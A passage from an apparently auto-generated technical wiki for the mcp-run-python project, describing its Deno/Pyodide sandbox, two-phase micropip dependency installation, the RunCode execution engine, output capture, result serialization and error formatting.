```

**Sources:** [mcp_run_python/code_sandbox.py]() (referenced in usage)

### run_mcp_server Integration

The convenience function `run_mcp_server` wraps environment preparation with server execution:

1. Calls `prepare_deno_env` to set up the environment
2. Spawns Deno subprocess with `subprocess.run`
3. Returns the subprocess exit code
4. Context manager automatically cleans up on exit

**Sources:** [mcp_run_python/main.py:22-67]()

## Error Handling

Environment preparation implements robust error handling at multiple levels:

### Installation Failure

If dependency installation returns a non-zero exit code:

```python
if p.returncode != 0:
    raise RuntimeError(
        f'`deno run ...` returned a non-zero exit code {p.returncode}: {"".join(stdout)}'
    )
```

The exception includes the complete stdout/stderr output from the Deno process, which contains micropip installation logs and any Python tracebacks from `prepare_env.py`.

### Cleanup Guarantee

The `finally` block ensures cleanup even on errors:

```python
try:
    # ... setup and installation ...
    yield DenoEnv(cwd, args)
finally:
    shutil.rmtree(cwd)
```

This prevents temporary directory leaks regardless of how the context manager exits (normal return, exception, or KeyboardInterrupt).

### Invalid Configuration

Validation occurs in `_deno_run_args`:

```python
if http_port is not None:
    if mode in ('streamable_http', 'streamable_http_stateless'):
        args.append(f'--port={http_port}')
    else:
        raise ValueError('Port is only supported for `streamable_http` modes')
```

**Sources:** [mcp_run_python/main.py:123-136](), [mcp_run_python/main.py:200-204]()

## Logging

The module uses Python's standard logging with the logger name `'mcp_run_python'`:

```python
logger = logging.getLogger(__name__)
```

**Log Messages:**

| Level | Location | Message |
|-------|----------|---------|
| DEBUG | [mcp_run_python/main.py:107]() | `'Copying from %s to %s...'` |
| INFO | [mcp_run_python/main.py:109]() | `'Installing dependencies %s...'` |
| INFO | [mcp_run_python/main.py:57-59]() | `'Running mcp-run-python via %s...'` (from `run_mcp_server`) |

**Custom Log Handling:** The `deps_log_handler` callback allows callers to capture installation logs for display to end users or logging systems without interfering with the main logger configuration.

**Sources:** [mcp_run_python/main.py:16](), [mcp_run_python/main.py:107-109]()

---

# Page: Dependency Management

# Dependency Management

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [build/prepare_env.py](build/prepare_env.py)
- [mcp_run_python/deno/deno.lock](mcp_run_python/deno/deno.lock)
- [uv.lock](uv.lock)

</details>



## Purpose and Scope

This page documents how Python package dependencies are installed and made available in the mcp-run-python sandbox environment. It covers the two-phase installation process, micropip integration, dependency specification mechanisms, and automatic transitive dependency resolution.

For information about code execution after dependencies are installed, see [Code Execution Engine](#5.3). For security implications of the two-phase model, see [Dependency Installation Security](#6.3).

---

## Overview

mcp-run-python uses [micropip](https://micropip.pyodide.org/) to install Python packages within the Pyodide WebAssembly environment. The system implements a two-phase installation process that separates dependency installation (with write permissions) from code execution (read-only), ensuring that untrusted user code cannot modify the filesystem.

**Sources:** [README.md:159-168](), [mcp_run_python/main.py:1-206]()

---

## Two-Phase Installation Architecture

### Installation Phase (Phase 1)

The first phase runs Deno with write permissions to install dependencies into the `node_modules` directory:

```mermaid
graph TB
    subgraph "Phase 1: Installation"
        Start["prepare_deno_env()"]
        Copy["Copy deno files<br/>to temp directory"]
        Install["subprocess.Popen()<br/>deno run"]
        Args["_deno_install_args()"]
        Perms["Permissions:<br/>--allow-net<br/>--allow-read=./node_modules<br/>--allow-write=./node_modules"]
        MainTS["src/main.ts noop"]
        Micropip["micropip.install()"]
        NodeModules["node_modules/<br/>dependency wheels"]
    end
    
    Start --> Copy
    Copy --> Args
    Args --> Perms
    Perms --> Install
    Install --> MainTS
    MainTS --> Micropip
    Micropip --> NodeModules
```

**Sources:** [mcp_run_python/main.py:96-117](), [mcp_run_python/main.py:157-169]()

### Execution Phase (Phase 2)

The second phase runs Deno with read-only access to the installed dependencies:

```mermaid
graph TB
    subgraph "Phase 2: Execution"
        Args2["_deno_run_args()"]
        Perms2["Permissions:<br/>--allow-net (optional)<br/>--allow-read=./node_modules<br/>NO write access"]
        DenoEnv["DenoEnv returned<br/>with args + cwd"]
        ServerRun["MCP Server runs<br/>with read-only deps"]
    end
    
    Args2 --> Perms2
    Perms2 --> DenoEnv
    DenoEnv --> ServerRun
```

**Sources:** [mcp_run_python/main.py:118-125](), [mcp_run_python/main.py:172-197]()

### Complete Flow Diagram

```mermaid
sequenceDiagram
    participant User
    participant prepare_deno_env
    participant deno_install as "Deno (Phase 1)"
    participant main_ts_noop as "main.ts (noop mode)"
    participant micropip
    participant node_modules as "node_modules/"
    participant deno_run as "Deno (Phase 2)"
    participant mcp_server as "MCP Server"
    
    User->>prepare_deno_env: dependencies=['numpy', 'pandas']
    prepare_deno_env->>prepare_deno_env: Create temp directory
    prepare_deno_env->>prepare_deno_env: Copy deno files
    
    rect rgb(240, 240, 240)
        Note over deno_install,node_modules: Phase 1: Installation with Write Permissions
        prepare_deno_env->>deno_install: _deno_install_args()
        deno_install->>main_ts_noop: --allow-write=./node_modules
        main_ts_noop->>micropip: install(['numpy', 'pandas'])
        micropip->>node_modules: Write wheels
        node_modules-->>prepare_deno_env: Installation complete
    end
    
    rect rgb(240, 240, 240)
        Note over deno_run,mcp_server: Phase 2: Execution with Read-Only Access
        prepare_deno_env->>deno_run: _deno_run_args()
        deno_run->>mcp_server: --allow-read=./node_modules
        mcp_server->>node_modules: Read-only access
        mcp_server-->>User: Server ready
    end
```

**Sources:** [mcp_run_python/main.py:68-129]()

---

## Dependency Specification

### Input Mechanisms

Dependencies can be specified through multiple interfaces:

| Interface | Parameter/Argument | Format | Example |
|-----------|-------------------|--------|---------|
| CLI | `--deps` | Comma-separated string | `--deps numpy,pandas` |
| `run_mcp_server()` | `dependencies` | List of strings | `dependencies=['numpy', 'pandas']` |
| `prepare_deno_env()` | `dependencies` | List of strings | `dependencies=['numpy==1.24.0']` |
| `code_sandbox()` | `dependencies` | List of strings | `dependencies=['requests']` |

**Sources:** [mcp_run_python/main.py:21-47](), [mcp_run_python/main.py:68-95]()

### Dependency Format

Dependencies follow standard pip package specifiers and are passed to micropip:

- Simple names: `'numpy'`, `'pandas'`
- Version pinning: `'numpy==1.24.0'`, `'pandas>=2.0.0'`
- VCS URLs: Not supported (Pyodide limitation)
- Local paths: Not supported (sandbox restriction)

**Sources:** [build/prepare_env.py:34-49]()

### Transmission to Deno

Dependencies are serialized as comma-separated strings in the `--deps` argument:

```mermaid
graph LR
    PyList["Python List<br/>['numpy', 'pandas']"]
    Join["','.join()"]
    DenoArg["--deps=numpy,pandas"]
    TSParse["TypeScript parse<br/>split(',')"]
    TSArray["['numpy', 'pandas']"]
    
    PyList --> Join
    Join --> DenoArg
    DenoArg --> TSParse
    TSParse --> TSArray
```

**Sources:** [mcp_run_python/main.py:168](), [mcp_run_python/main.py:191]()

---

## Micropip Installation Process

### Core Installation Logic

The `prepare_env()` function in `build/prepare_env.py` orchestrates dependency installation within the Pyodide runtime:

```mermaid
graph TB
    PrepEnv["prepare_env()<br/>(async function)"]
    SetLimit["sys.setrecursionlimit(400)"]
    AddExtras["_add_extra_dependencies()"]
    MicropipLog["_micropip_logging()<br/>context manager"]
    MicropipInstall["micropip.install()<br/>keep_going=True"]
    InvalidCache["importlib.invalidate_caches()"]
    Success["Success<br/>(dependencies list)"]
    Error["Error<br/>(error message)"]
    
    PrepEnv --> SetLimit
    SetLimit --> AddExtras
    AddExtras --> MicropipLog
    MicropipLog --> MicropipInstall
    MicropipInstall --> |Success| InvalidCache
    MicropipInstall --> |Exception| Error
    InvalidCache --> Success
```

**Sources:** [build/prepare_env.py:34-49]()

### Key Implementation Details

#### Recursion Limit
```python
sys.setrecursionlimit(400)
```
Sets a conservative recursion limit suitable for the WebAssembly environment to prevent stack overflow.

**Sources:** [build/prepare_env.py:35]()

#### Keep Going Flag
```python
await micropip.install(dependencies, keep_going=True)
```
The `keep_going=True` parameter allows installation to continue even if some packages fail, maximizing the number of successfully installed dependencies.

**Sources:** [build/prepare_env.py:42]()

#### Import Cache Invalidation
```python
importlib.invalidate_caches()
```
After installation, Python's import caches must be invalidated to ensure newly installed packages are discoverable.

**Sources:** [build/prepare_env.py:43]()

---

## Automatic Transitive Dependencies

### Extra Dependencies Addition

The system automatically adds known transitive dependencies that micropip may not install correctly:

```mermaid
graph TB
    Input["Input dependencies"]
    AddExtras["_add_extra_dependencies()"]
    
    subgraph "Dependency Checks"
        CheckLogfire["starts with 'logfire'?"]
        CheckRich["starts with 'rich'?"]
        CheckFastAPI["starts with 'fastapi'?"]
        CheckHTTPX["starts with 'httpx'?"]
        CheckPydanticAI["starts with 'pydantic_ai'?"]
    end
    
    subgraph "Extra Dependencies"
        Pygments["Add 'pygments'"]
        SSL["Add 'ssl'"]
        TypingExt["Add 'typing_extensions>=4.12'"]
    end
    
    Output["Enhanced dependencies"]
    
    Input --> AddExtras
    AddExtras --> CheckLogfire
    AddExtras --> CheckRich
    AddExtras --> CheckFastAPI
    AddExtras --> CheckHTTPX
    AddExtras --> CheckPydanticAI
    
    CheckLogfire --> |Yes| Pygments
    CheckRich --> |Yes| Pygments
    CheckFastAPI --> |Yes| SSL
    CheckHTTPX --> |Yes| SSL
    CheckPydanticAI --> |Yes| SSL
    CheckPydanticAI --> |Yes| TypingExt
    
    Pygments --> Output
    SSL --> Output
    TypingExt --> Output
    AddExtras --> Output
```

**Sources:** [build/prepare_env.py:77-99]()

### Workaround Rationale

| Dependency | Extra Required | Reason |
|-----------|----------------|--------|
| `logfire`, `rich` | `pygments` | Rich requires pygments for syntax highlighting |
| `fastapi`, `httpx`, `pydantic_ai` | `ssl` | SSL/TLS support required for HTTPS |
| `pydantic_ai` | `typing_extensions>=4.12` | Pydantic AI requires recent typing extensions |

This addresses a known micropip limitation where transitive dependencies are not always installed correctly ([micropip issue #204](https://github.com/pyodide/micropip/issues/204)).

**Sources:** [build/prepare_env.py:77-99]()

---

## Logging and Error Handling

### Installation Logging

```mermaid
graph TB
    LogSetup["_micropip_logging()<br/>context manager"]
    Logger["logging.getLogger('micropip')"]
    FileHandler["FileHandler('micropip.log')"]
    Install["micropip.install()"]
    Subprocess["subprocess.Popen()<br/>captures stdout/stderr"]
    ParseLogs["Parse log lines<br/>split on '|'"]
    Handler["deps_log_handler()<br/>optional callback"]
    
    LogSetup --> Logger
    Logger --> FileHandler
    FileHandler --> Install
    Install --> Subprocess
    Subprocess --> ParseLogs
    ParseLogs --> Handler
```

**Sources:** [build/prepare_env.py:102-119](), [mcp_run_python/main.py:103-114]()

### Log Format

Logs are emitted with an optional severity prefix:
- Format: `level|message` or just `message`
- Levels: `debug`, `info`, `notice`, `warning`, `error`, `critical`, `alert`, `emergency`

The Python orchestration layer parses these logs and forwards them to an optional `deps_log_handler` callback:

**Sources:** [mcp_run_python/main.py:109-112]()

### Error Handling Flow

```mermaid
graph TB
    InstallStart["micropip.install()"]
    Success["Installation success"]
    Exception["Exception raised"]
    ReadLogs["Read micropip.log"]
    Traceback["Get traceback"]
    ErrorObj["Error(message=logs + traceback)"]
    Return["Return Error object"]
    RuntimeError["Raise RuntimeError<br/>in prepare_deno_env"]
    
    InstallStart --> |Success| Success
    InstallStart --> |Failure| Exception
    Exception --> ReadLogs
    ReadLogs --> Traceback
    Traceback --> ErrorObj
    ErrorObj --> Return
    Return --> RuntimeError
```

When installation fails:
1. Micropip logs are read from `micropip.log`
2. Python traceback is captured
3. Both are combined into an `Error` object
4. The error propagates to `prepare_deno_env()` which raises `RuntimeError`

**Sources:** [build/prepare_env.py:44-47](), [mcp_run_python/main.py:115-116]()

---

## Build-Time Code Generation

The Python dependency installation logic in `prepare_env.py` is embedded into TypeScript at build time:

```mermaid
graph LR
    BuildPy["build/build.py"]
    PrepEnvPy["build/prepare_env.py"]
    ReadCode["Read Python source"]
    EmbedTS["Embed as string"]
    PrepEnvTS["src/prepareEnvCode.ts"]
    MainTS["src/main.ts"]
    Pyodide["Pyodide.runPythonAsync()"]
    
    BuildPy --> PrepEnvPy
    PrepEnvPy --> ReadCode
    ReadCode --> EmbedTS
    EmbedTS --> PrepEnvTS
    PrepEnvTS --> MainTS
    MainTS --> Pyodide
```

This allows the same Python code to be:
1. Tested independently in the build environment
2. Executed inside Pyodide at runtime

**Sources:** [build/prepare_env.py:1-120]()

---

## Usage Examples

### CLI Usage
```bash
# Install numpy and pandas
uvx mcp-run-python --deps numpy,pandas stdio

# Install with version constraints
uvx mcp-run-python --deps "numpy>=1.24.0,pandas<3.0" stdio
```

### Programmatic Usage
```python
from mcp_run_python import prepare_deno_env

# Synchronous
with prepare_deno_env('stdio', dependencies=['numpy', 'scipy']) as env:
    # env.cwd and env.args ready for use
    pass

# Asynchronous
async with async_prepare_deno_env('stdio', dependencies=['numpy']) as env:
    # Dependencies installed and ready
    pass
```

### Code Sandbox Usage
```python
from mcp_run_python import code_sandbox

async with code_sandbox(dependencies=['requests', 'beautifulsoup4']) as sandbox:
    result = await sandbox.eval("""
import requests
response = requests.get('https://api.github.com')
response.status_code
""")
```

**Sources:** [README.md:30-168](), [mcp_run_python/main.py:68-155]()

---

## Summary

The dependency management system in mcp-run-python provides:

1. **Secure two-phase installation**: Write permissions during installation, read-only during execution
2. **Standard pip syntax**: Compatible with version specifiers and package names
3. **Automatic enhancement**: Adds known transitive dependencies automatically
4. **Comprehensive logging**: Installation progress captured and optionally forwarded
5. **Graceful error handling**: Detailed error messages with logs and tracebacks

This architecture ensures that Python packages are available in the sandbox while maintaining strong security boundaries between trusted installation code and untrusted user code.

**Sources:** [README.md:159-168](), [mcp_run_python/main.py:1-206](), [build/prepare_env.py:1-120]()

---

# Page: Code Execution Engine

# Code Execution Engine

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [build/prepare_env.py](build/prepare_env.py)
- [mcp_run_python/deno/src/runCode.ts](mcp_run_python/deno/src/runCode.ts)

</details>



## Purpose and Scope

This page documents the code execution engine that runs Python code within Pyodide. The core component is the `RunCode` TypeScript class, which manages Pyodide initialization, dependency installation, code execution, and result formatting. 

For information about MCP protocol integration and tool registration, see [MCP Server Implementation](#6.4). For dependency management details, see [Dependency Management](#6.2). For the Python-layer orchestration, see [Python Orchestration Layer](#5.2).

**Sources:** [mcp_run_python/deno/src/runCode.ts:1-220]()

## RunCode Class Architecture

The `RunCode` class [mcp_run_python/deno/src/runCode.ts:18-141]() serves as the execution engine, maintaining Pyodide state across multiple code executions and managing output capture.

### Class Structure

```mermaid
classDiagram
    class RunCode {
        -output: string[]
        -pyodide?: PyodideInterface
        -preparePyEnv?: PreparePyEnv
        -prepPromise?: Promise~PrepResult~
        +run(dependencies, log, file?, globals?, alwaysReturnJson) Promise~RunSuccess|RunError~
        -prepEnv(dependencies, log) Promise~PrepResult~
        -takeOutput(sys) string[]
    }
    
    class PyodideInterface {
        +loadPackage(pkgs, options)
        +runPythonAsync(code, options)
        +pyimport(module)
        +toPy(value)
    }
    
    class PreparePyEnv {
        +prepare_env(files) Promise~PrepareSuccess|PrepareError~
        +dump_json(value, always_return_json) string|null
    }
    
    class RunSuccess {
        +status: "success"
        +output: string[]
        +returnValueJson: string|null
    }
    
    class RunError {
        +status: "install-error"|"run-error"
        +output: string[]
        +error: string
    }
    
    RunCode --> PyodideInterface : manages
    RunCode --> PreparePyEnv : uses
    RunCode ..> RunSuccess : returns
    RunCode ..> RunError : returns
```

| Field | Type | Purpose |
|-------|------|---------|
| `output` | `string[]` | Accumulates stdout/stderr from Pyodide |
| `pyodide` | `PyodideInterface?` | Cached Pyodide instance after initialization |
| `preparePyEnv` | `PreparePyEnv?` | Python module for dependency installation and JSON serialization |
| `prepPromise` | `Promise<PrepResult>?` | In-flight initialization promise to prevent duplicate setup |

**Sources:** [mcp_run_python/deno/src/runCode.ts:18-23]()

## Pyodide Initialization Process

The `prepEnv` method [mcp_run_python/deno/src/runCode.ts:84-132]() initializes Pyodide with custom output handlers and installs the dependency management infrastructure.

### Initialization Sequence

```mermaid
sequenceDiagram
    participant RC as RunCode
    participant Pyodide as PyodideInterface
    participant FS as Pyodide Filesystem
    participant PE as prepare_env module
    
    RC->>Pyodide: loadPyodide({stdout, stderr})
    Note over Pyodide: Configure output callbacks<br/>to log and accumulate
    
    RC->>Pyodide: Override loadPackage
    Note over RC: Suppress package loading<br/>stdout/stderr
    
    RC->>Pyodide: loadPackage(['micropip', 'pydantic'])
    Pyodide-->>RC: Base packages loaded
    
    RC->>Pyodide: pyimport('sys')
    RC->>Pyodide: pyimport('pathlib')
    
    RC->>FS: Create /tmp/mcp_run_python
    RC->>FS: Write _prepare_env.py
    Note over FS: Inline Python code from<br/>preparePythonCode constant
    
    RC->>Pyodide: pyimport('_prepare_env')
    Pyodide-->>RC: PreparePyEnv module
    
    RC->>PE: prepare_env(dependencies)
    PE->>PE: Install via micropip
    PE-->>RC: PrepareSuccess | PrepareError
    
    RC-->>RC: Cache pyodide, preparePyEnv
```

### Output Capture Configuration

Pyodide is initialized with custom stdout/stderr handlers [mcp_run_python/deno/src/runCode.ts:88-97]():

```typescript
const pyodide = await loadPyodide({
  stdout: (msg) => {
    log('info', msg)
    this.output.push(msg)
  },
  stderr: (msg) => {
    log('warning', msg)
    this.output.push(msg)
  },
})
```

This dual-purpose system:
1. Logs messages via the MCP logging callback for real-time monitoring
2. Accumulates messages in the `output` array for inclusion in execution results

### Package Loading Override

The system overrides `loadPackage` to suppress verbose package installation output [mcp_run_python/deno/src/runCode.ts:100-110]():

```typescript
const origLoadPackage = pyodide.loadPackage
pyodide.loadPackage = (pkgs, options) =>
  origLoadPackage(pkgs, {
    messageCallback: (msg: string) => log('debug', msg),
    errorCallback: (msg: string) => {
      log('error', msg)
      this.output.push(`install error: ${msg}`)
    },
    ...options,
  })
```

This routes informational messages to debug-level logging while capturing errors.

**Sources:** [mcp_run_python/deno/src/runCode.ts:84-132]()

## Dependency Installation Integration

The system loads Python dependency installation logic from an inlined Python script [mcp_run_python/deno/src/runCode.ts:115-123]().

### prepare_env Module Loading

```mermaid
graph TB
    subgraph "Build Time"
        BuildScript["build/build.py"]
        PrepEnvPy["build/prepare_env.py"]
        BuildScript -->|reads| PrepEnvPy
        BuildScript -->|generates| PrepEnvTS["prepareEnvCode.ts<br/>preparePythonCode constant"]
    end
    
    subgraph "Runtime"
        RunCode["RunCode.prepEnv()"]
        PyodideFS["Pyodide Filesystem<br/>/tmp/mcp_run_python/"]
        PrepEnvMod["_prepare_env module"]
        
        RunCode -->|writes| PyodideFS
        PyodideFS -->|contains| PrepEnvCode["_prepare_env.py"]
        RunCode -->|pyimport| PrepEnvMod
    end
    
    PrepEnvTS -.->|embedded at runtime| RunCode
```

The `prepare_env.py` script [build/prepare_env.py:1-120]() is written to Pyodide's virtual filesystem and imported as a Python module [mcp_run_python/deno/src/runCode.ts:119-123]():

```typescript
const dirPath = '/tmp/mcp_run_python'
sys.path.append(dirPath)
const pathlib = pyodide.pyimport('pathlib')
pathlib.Path(dirPath).mkdir()
pathlib.Path(`${dirPath}/${moduleName}.py`).write_text(preparePythonCode)
const preparePyEnv: PreparePyEnv = pyodide.pyimport(moduleName)
```

### Dependency Installation

The `prepare_env` function [build/prepare_env.py:34-49]() installs packages using micropip:

| Step | Implementation | Error Handling |
|------|----------------|----------------|
| Recursion limit | `sys.setrecursionlimit(400)` | Prevents stack overflow in complex imports |
| Extra dependencies | `_add_extra_dependencies()` | Workaround for micropip transitive dependency issues |
| Installation | `await micropip.install(dependencies, keep_going=True)` | Captures logs to file, continues on individual package failures |
| Cache invalidation | `importlib.invalidate_caches()` | Ensures new modules are discoverable |
| Error reporting | Combines micropip logs with traceback | Returns detailed error message |

**Sources:** [mcp_run_python/deno/src/runCode.ts:115-126](), [build/prepare_env.py:34-49]()

## Code Execution Flow

The `run` method [mcp_run_python/deno/src/runCode.ts:24-82]() orchestrates the complete execution lifecycle, from environment initialization to result formatting.

### Execution State Machine

```mermaid
stateDiagram-v2
    [*] --> CheckCache: run() called
    
    CheckCache --> UseCached: pyodide && preparePyEnv exist
    CheckCache --> InitializeNew: No cached instance
    
    InitializeNew --> WaitForPrep: prepPromise exists
    InitializeNew --> StartPrep: No prepPromise
    
    StartPrep --> WaitForPrep: Create prepPromise
    WaitForPrep --> CheckPrepStatus: await prepPromise
    
    CheckPrepStatus --> ReturnInstallError: prepareStatus.kind == 'error'
    CheckPrepStatus --> ExecuteCode: prepareStatus.kind == 'success'
    UseCached --> ExecuteCode: Skip preparation
    
    ExecuteCode --> ReturnSuccess: runPythonAsync succeeds
    ExecuteCode --> ReturnRunError: runPythonAsync throws
    
    ReturnInstallError --> [*]: Return RunError
    ReturnRunError --> [*]: Return RunError
    ReturnSuccess --> [*]: Return RunSuccess
```

### Environment Initialization Logic

The method implements lazy initialization with promise caching [mcp_run_python/deno/src/runCode.ts:35-49]():

```typescript
if (this.pyodide && this.preparePyEnv) {
  // Use cached instance
  pyodide = this.pyodide
  preparePyEnv = this.preparePyEnv
} else {
  if (!this.prepPromise) {
    this.prepPromise = this.prepEnv(dependencies, log)
  }
  const prep = await this.prepPromise
  // Extract results and cache instances
}
```

This pattern ensures:
- Only one initialization happens even with concurrent calls
- Subsequent executions reuse the same Pyodide instance
- Dependency installation errors are reported before code execution

### Code Execution with Globals

Python code execution uses Pyodide's `runPythonAsync` with injected globals [mcp_run_python/deno/src/runCode.ts:58-67]():

```typescript
const rawValue = await pyodide.runPythonAsync(file.content, {
  globals: pyodide.toPy({ ...(globals || {}), __name__: '__main__' }),
  filename: file.name,
})
```

| Parameter | Purpose | Implementation Detail |
|-----------|---------|----------------------|
| `file.content` | Python source code | String of Python code to execute |
| `globals` | Context injection | Merged with `__name__: '__main__'` to simulate top-level execution |
| `filename` | Error reporting | Used in Python tracebacks for better debugging |

The `toPy` conversion transforms JavaScript objects into Python-compatible proxies, enabling bidirectional data exchange.

**Sources:** [mcp_run_python/deno/src/runCode.ts:24-82]()

## Output Capture System

The output capture system maintains execution context separation while aggregating stdout/stderr from Python code.

### Output Flow Architecture

```mermaid
graph LR
    subgraph "Python Execution"
        PyCode["User Python Code"]
        PyStdout["sys.stdout"]
        PyStderr["sys.stderr"]
    end
    
    subgraph "Pyodide Layer"
        PyodideStdout["Pyodide stdout callback"]
        PyodideStderr["Pyodide stderr callback"]
    end
    
    subgraph "RunCode Instance"
        OutputArray["output: string[]"]
        TakeOutput["takeOutput(sys)"]
    end
    
    subgraph "MCP Layer"
        LogCallback["log(level, data)"]
        ToolResult["ToolResult.content"]
    end
    
    PyCode --> PyStdout
    PyCode --> PyStderr
    PyStdout --> PyodideStdout
    PyStderr --> PyodideStderr
    
    PyodideStdout --> LogCallback
    PyodideStdout --> OutputArray
    PyodideStderr --> LogCallback
    PyodideStderr --> OutputArray
    
    TakeOutput --> OutputArray
    TakeOutput --> ToolResult
```

### Output Lifecycle

The `takeOutput` method [mcp_run_python/deno/src/runCode.ts:134-140]() implements a flush-and-reset pattern:

```typescript
private takeOutput(sys: any): string[] {
  sys.stdout.flush()
  sys.stderr.flush()
  const output = this.output
  this.output = []
  return output
}
```

This ensures:
1. All pending output is flushed from Python's buffered streams
2. The current output array is captured atomically
3. The array is reset for the next execution
4. Each execution result contains only its own output

**Sources:** [mcp_run_python/deno/src/runCode.ts:88-97](), [mcp_run_python/deno/src/runCode.ts:134-140]()

## Result Formatting

The system provides two serialization formats for execution results: XML and JSON.

### Result Type Hierarchy

```mermaid
classDiagram
    class RunSuccess {
        +status: "success"
        +output: string[]
        +returnValueJson: string | null
    }
    
    class RunError {
        +status: "install-error" | "run-error"
        +output: string[]
        +error: string
    }
    
    class XMLFormatter {
        +asXml(result) string
        -escapeClosing(tag) function
    }
    
    class JSONFormatter {
        +asJson(result) string
    }
    
    RunSuccess --|> Result
    RunError --|> Result
    XMLFormatter ..> Result : formats
    JSONFormatter ..> Result : formats
```

### XML Serialization

The `asXml` function [mcp_run_python/deno/src/runCode.ts:156-176]() generates structured XML with tag-aware escaping:

```xml
<status>success</status>
<output>
  stdout line 1
  stderr line 2
</output>
<return_value>
  {"key": "value"}
</return_value>
```

For errors:
```xml
<status>run-error</status>
<output>
  execution output
</output>
<error>
  Traceback (most recent call last):
    File "main.py", line 5
  NameError: name 'undefined_var' is not defined
</error>
```

The `escapeClosing` helper [mcp_run_python/deno/src/runCode.ts:189-195]() prevents XML injection by escaping closing tags within content:

```typescript
function escapeClosing(closingTag: string): (str: string) => string {
  const regex = new RegExp(`</?\\s*${closingTag}(?:.*?>)?`, 'gi')
  const onMatch = (match: string) => {
    return match.replace(/</g, '&lt;').replace(/>/g, '&gt;')
  }
  return (str) => str.replace(regex, onMatch)
}
```

This ensures that if user code prints `</output>`, it becomes `&lt;/output&gt;`, preventing premature tag closure.

### JSON Serialization

The `asJson` function [mcp_run_python/deno/src/runCode.ts:178-187]() produces standard JSON:

```json
{
  "status": "success",
  "output": ["line 1", "line 2"],
  "return_value": {"parsed": "json"}
}
```

The `return_value` field is already JSON (from `preparePyEnv.dump_json`), so it's parsed before re-serialization to avoid double-encoding.

**Sources:** [mcp_run_python/deno/src/runCode.ts:143-187]()

## Return Value Serialization

Python return values are serialized using `pydantic_core.to_json` [build/prepare_env.py:52-74]() with custom fallback handling.

### Serialization Strategy

```mermaid
graph TD
    RawValue["Python return value"]
    CheckNone{"value is None?"}
    CheckString{"value is str?"}
    CheckAlwaysJson{"alwaysReturnJson?"}
    
    RawValue --> CheckNone
    CheckNone -->|Yes| ReturnNull["return null"]
    CheckNone -->|No| CheckString
    
    CheckString -->|Yes| CheckAlwaysJson
    CheckString -->|No| SerializeJSON["to_json(value, fallback)"]
    
    CheckAlwaysJson -->|False| ReturnRaw["return value as-is"]
    CheckAlwaysJson -->|True| SerializeJSON
    
    SerializeJSON --> JSONString["JSON string"]
```

### Fallback Handlers

The `_json_fallback` function [build/prepare_env.py:63-74]() handles non-standard types:

| Type Pattern | Module | Conversion Strategy | Example |
|--------------|--------|---------------------|---------|
| NumPy arrays | `numpy` | `value.tolist()` | `np.array([1,2,3])` → `[1,2,3]` |
| NumPy scalars | `numpy` | `value.item()` | `np.int64(42)` → `42` |
| Pyodide FFI objects | `pyodide.ffi` | `value.to_py()` | JavaScript proxy → Python object |
| Other | Any | `repr(value)` | Custom objects → string representation |

This enables seamless serialization of scientific computing results while maintaining type information where possible.

**Sources:** [build/prepare_env.py:52-74](), [mcp_run_python/deno/src/runCode.ts:66]()

## Error Handling and Formatting

Python exceptions are formatted for readability by removing Pyodide-internal stack frames.

### Error Cleanup Pipeline

```mermaid
graph LR
    PyException["Python Exception"]
    ToString["err.toString()"]
    RemovePrefix["Remove 'PythonError: '"]
    RemoveFrames["Remove /lib/python*.zip frames"]
    FormattedError["Clean traceback"]
    
    PyException --> ToString
    ToString --> RemovePrefix
    RemovePrefix --> RemoveFrames
    RemoveFrames --> FormattedError
```

The `formatError` function [mcp_run_python/deno/src/runCode.ts:197-206]() applies transformations:

```typescript
function formatError(err: any): string {
  let errStr = err.toString()
  errStr = errStr.replace(/^PythonError: +/, '')
  // Remove frames from inside pyodide
  errStr = errStr.replace(
    / {2}File "\/lib\/python\d+\.zip\/_pyodide\/.*\n {4}.*\n(?: {4}.*\n)*/g,
    '',
  )
  return errStr
}
```

### Before and After Example

**Raw error:**
```
PythonError: Traceback (most recent call last):
  File "/lib/python3.11.zip/_pyodide/_base.py", line 501, in eval_code_async
    await CodeRunner(
  File "/lib/python3.11.zip/_pyodide/_base.py", line 347, in run_async
    coroutine = eval(self.code, globals, locals)
  File "main.py", line 3, in <module>
    print(undefined_variable)
NameError: name 'undefined_variable' is not defined
```

**Formatted error:**
```
Traceback (most recent call last):
  File "main.py", line 3, in <module>
    print(undefined_variable)
NameError: name 'undefined_variable' is not defined
```

This focuses the error message on user code while hiding Pyodide's internal execution machinery.

**Sources:** [mcp_run_python/deno/src/runCode.ts:68-73](), [mcp_run_python/deno/src/runCode.ts:197-206]()

## Execution Result Types

The TypeScript type system defines two result variants with discriminated union on `status`.

### Type Definitions

**RunSuccess** [mcp_run_python/deno/src/runCode.ts:143-148]():
```typescript
interface RunSuccess {
  status: 'success'
  output: string[]
  returnValueJson: string | null
}
```

**RunError** [mcp_run_python/deno/src/runCode.ts:150-154]():
```typescript
interface RunError {
  status: 'install-error' | 'run-error'
  output: string[]
  error: string
}
```

### Status Values

| Status | Meaning | When Generated |
|--------|---------|----------------|
| `success` | Code executed without exceptions | Normal execution path |
| `install-error` | Dependency installation failed | `prepare_env` returned error |
| `run-error` | Code execution threw exception | `runPythonAsync` threw error |

The `status` field enables type-safe pattern matching in TypeScript and structured error handling in MCP tool responses.

**Sources:** [mcp_run_python/deno/src/runCode.ts:143-154]()

## Supporting Type Definitions

The module defines interfaces for Pyodide integration and Python module APIs.

### Key Interfaces

**CodeFile** [mcp_run_python/deno/src/runCode.ts:6-9]():
```typescript
interface CodeFile {
  name: string    // Filename for tracebacks
  content: string // Python source code
}
```

**PrepResult** [mcp_run_python/deno/src/runCode.ts:11-16]():
```typescript
interface PrepResult {
  pyodide: PyodideInterface
  preparePyEnv: PreparePyEnv
  sys: any
  prepareStatus: PrepareSuccess | PrepareError
}
```

**PreparePyEnv** [mcp_run_python/deno/src/runCode.ts:216-219]():
```typescript
interface PreparePyEnv {
  prepare_env: (files: CodeFile[]) => Promise<PrepareSuccess | PrepareError>
  dump_json: (value: any, always_return_json: boolean) => string | null
}
```

These interfaces bridge TypeScript's static typing with Pyodide's dynamic Python objects, providing type safety at the language boundary.

**Sources:** [mcp_run_python/deno/src/runCode.ts:6-16](), [mcp_run_python/deno/src/runCode.ts:208-219]()

---

# Page: MCP Server Implementation

# MCP Server Implementation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [mcp_run_python/deno/src/main.ts](mcp_run_python/deno/src/main.ts)
- [tests/test_mcp_servers.py](tests/test_mcp_servers.py)

</details>



